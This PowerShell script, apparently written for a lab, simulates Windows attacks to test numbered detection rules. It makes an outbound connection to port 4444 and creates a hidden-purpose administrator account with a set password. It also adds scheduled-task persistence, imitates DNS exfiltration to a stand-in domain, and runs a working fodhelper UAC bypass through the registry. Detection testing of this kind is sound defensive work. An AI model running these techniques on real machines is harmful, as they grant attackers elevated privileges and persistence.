# Simulation d'attaques Windows - Axe 3 (Ismail / M3)
Write-Host "[1/5] Test 4 - Connexion sortante IP malveillante (Regle 100201)..." -ForegroundColor Cyan
Test-NetConnection -ComputerName 100.66.113.71 -Port 4444

Write-Host "[2/5] Tests 5 & 3 - Creation compte local et ajout Administrateurs (Regles 100140 + 100120)..." -ForegroundColor Cyan
net user intrus_m3 "P@ssw0rd2026!" /add
net localgroup Administrateurs intrus_m3 /add
net localgroup Administrators intrus_m3 /add 2>$null

Write-Host "[3/5] Test 6 - Persistance tache planifiee (Regle 100141)..." -ForegroundColor Cyan
schtasks /create /tn "SysUpdater_M3" /tr "cmd.exe /c whoami" /sc once /st 23:59 /f

Write-Host "[4/5] Test 7 - Exfiltration DNS volumetrique (Regles 100130 + 100131 + 100202)..." -ForegroundColor Cyan
1..20 | ForEach-Object { Resolve-DnsName -Name "chunk$($_)-4a7f9c2e8b1d6034f9a1c2e4b8d0.exfil-lab.test" -ErrorAction SilentlyContinue | Out-Null }

Write-Host "[5/5] Test 9 - UAC Bypass via fodhelper.exe (Regle 100121)..." -ForegroundColor Cyan
New-Item "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force | Out-Null
New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value "" -Force | Out-Null
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(default)" -Value "cmd.exe /c whoami" -Force
Start-Process "C:\Windows\System32\fodhelper.exe"
